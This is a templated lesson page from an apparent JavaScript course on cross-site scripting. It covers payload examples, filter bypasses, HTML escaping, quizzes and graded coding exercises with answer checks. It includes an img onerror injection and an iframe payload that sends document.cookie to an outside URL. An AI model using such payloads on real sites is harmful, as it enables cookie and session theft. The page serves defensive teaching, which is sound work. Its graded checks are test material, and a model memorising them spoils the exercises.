# ![ico-30 study] XSS

{{intro_1}}
{{intro_2}}

{{intro_3}}

___

## ![ico-25 icon] {{g_how}}

{{how_1}}

{{how_2}}

~~~html
&lt;img src="x" onerror="document.body.innerHTML = String.fromCharCode(88, 83, 83)">
~~~

{{how_3}}

{{how_4}}

![](illustrations/xss-attack.svg)

{{how_5}}

{{how_6}}

~~~html
&lt;iframe src="js/attack.html"
  onmouseover="window.open('https://garevna.github.io/js-samples/js/attack.html#' + document.cookie, '_self')">
&lt;/iframe>
~~~

{{how_7}}

___

## ![ico-25 icon] {{g_try}}

{{try_1}}

{{{xss-sandbox.js}}}

___

## ![ico-25 icon] {{g_defence}}

### ![ico-20 icon] {{filter_title}}: includes • toLowerCase

{{filter_1}}

~~~demo
> var comment = '<IMG SRC=x onerror=steal()>'
< undefined
> comment.includes('<img')
< false
> comment.toLowerCase().includes('<img')
< true
~~~

{{filter_2}}

{{filter_3}}

___

### ![ico-20 icon] {{escape_title}}: replaceAll

{{escape_1}}

![](illustrations/xss-defence.svg)

| **~&amp;~** | **~&amp;amp;~** |
| **~&lt;~** | **~&amp;lt;~** |
| **~&gt;~** | **~&amp;gt;~** |
| **~"~** | **~&amp;quot;~** |
| **~'~** | **~&amp;#39;~** |

{{escape_2}}

~~~js
function escapeHtml (text) {
  return text
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;')
}
~~~

~~~demo
> escapeHtml('<b>Hi</b>')
< '&lt;b&gt;Hi&lt;/b&gt;'
> escapeHtml('Tom & Jerry')
< 'Tom &amp; Jerry'
~~~

{{escape_3}}

~~~demo
> '<'.replaceAll('<', '&lt;').replaceAll('&', '&amp;')
< '&amp;lt;'
~~~

{{escape_4}}

___

## ![ico-25 icon] {{g_debug}}

{{debug_1}}

![](illustrations/xss-debugger.svg)

1. {{step_1}}
2. {{step_2}}
3. {{step_3}}
4. {{step_4}}
5. {{step_5}}
6. {{step_6}}
7. {{step_7}}
8. {{step_8}}

{{debug_2}}

___

## ![ico-25 hw] {{common.tests}}

♣♣♣♣
? {{test01Question}}

- {{test01Variant1}}
= {{test01Variant1Answer}}

+ {{test01Variant2}}
= {{test01Variant2Answer}}

- {{test01Variant3}}
= {{test01Variant3Answer}}

- {{test01Variant4}}
= {{test01Variant4Answer}}

? {{test02Question}}

~~~js
console.log('<IMG SRC=x>'.includes('<img'))
~~~

- {{test02Variant1}}
= {{test02Variant1Answer}}

+ {{test02Variant2}}
= {{test02Variant2Answer}}

- {{test02Variant3}}
= {{test02Variant3Answer}}

- {{test02Variant4}}
= {{test02Variant4Answer}}

? {{test03Question}}

+ {{test03Variant1}}
= {{test03Variant1Answer}}

- {{test03Variant2}}
= {{test03Variant2Answer}}

- {{test03Variant3}}
= {{test03Variant3Answer}}

- {{test03Variant4}}
= {{test03Variant4Answer}}

? {{test04Question}}

~~~js
console.log('<b>'.replaceAll('<', '&lt;').replaceAll('&', '&amp;'))
~~~

- {{test04Variant1}}
= {{test04Variant1Answer}}

+ {{test04Variant2}}
= {{test04Variant2Answer}}

- {{test04Variant3}}
= {{test04Variant3Answer}}

- {{test04Variant4}}
= {{test04Variant4Answer}}

? {{test05Question}}

+ {{test05Variant1}}
= {{test05Variant1Answer}}

- {{test05Variant2}}
= {{test05Variant2Answer}}

- {{test05Variant3}}
= {{test05Variant3Answer}}

- {{test05Variant4}}
= {{test05Variant4Answer}}

? {{test06Question}}

+ {{test06Variant1}}
= {{test06Variant1Answer}}

- {{test06Variant2}}
= {{test06Variant2Answer}}

- {{test06Variant3}}
= {{test06Variant3Answer}}

- {{test06Variant4}}
= {{test06Variant4Answer}}
♣♣♣♣

___

## ![ico-25 hw] {{common.quest}}

♠♠♠♠ {{quest01Task}}
function testUserText (userText) {
  if (userText.includes('<script')) {
    return 'XSS attack repelled'
  }
  return userText
}

console.log(testUserText('<img src="x" onerror="steal()">'))
???
? 3 | {{quest01Check1}}
testUserText('<img src="x" onerror="steal()">').startsWith('XSS attack repelled')

? 2 | {{quest01Check2}}
testUserText('<IFRAME SRC=x>').startsWith('XSS attack repelled')

? 2 | {{quest01Check3}}
testUserText('<b>').includes(String(new Date().getFullYear()))

? 1 | {{quest01Check4}}
testUserText('Nice lesson, thanks!') === 'Nice lesson, thanks!'
♠♠♠♠

♠♠♠♠ {{quest02Task}}
function escapeHtml (text) {
  return text
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('&', '&amp;')
    .replaceAll('"', '&quot;')
}

console.log(escapeHtml('<b>Tom & Jerry</b>'))
???
? 3 | {{quest02Check1}}
escapeHtml('<b>') === '&lt;b&gt;'

? 2 | {{quest02Check2}}
escapeHtml('Tom & Jerry') === 'Tom &amp; Jerry'

? 1 | {{quest02Check3}}
escapeHtml('"') === '&quot;'

? 2 | {{quest02Check4}}
escapeHtml("'") === '&#39;'
♠♠♠♠

♠♠♠♠ {{quest03Task}}
function safeName (name) {
  return name.replaceAll('<', '&lt;').slice(0, 20)
}

console.log('Hi, ' + safeName('  <b>Ann</b>  ') + '!')
???
? 2 | {{quest03Check1}}
safeName('  Ann  ') === 'Ann'

? 3 | {{quest03Check2}}
safeName('<b>') === '&lt;b&gt;'

? 3 | {{quest03Check3}}
safeName('aaaaaaaaaaaaaaaaaaa<') === 'aaaaaaaaaaaaaaaaaaa&lt;'
♠♠♠♠

___

[![ico-20 link] XSS](https://owasp.org/www-community/attacks/xss/)
[![ico-20 link] websitesecurity](https://www.acunetix.com/websitesecurity/cross-site-scripting/)
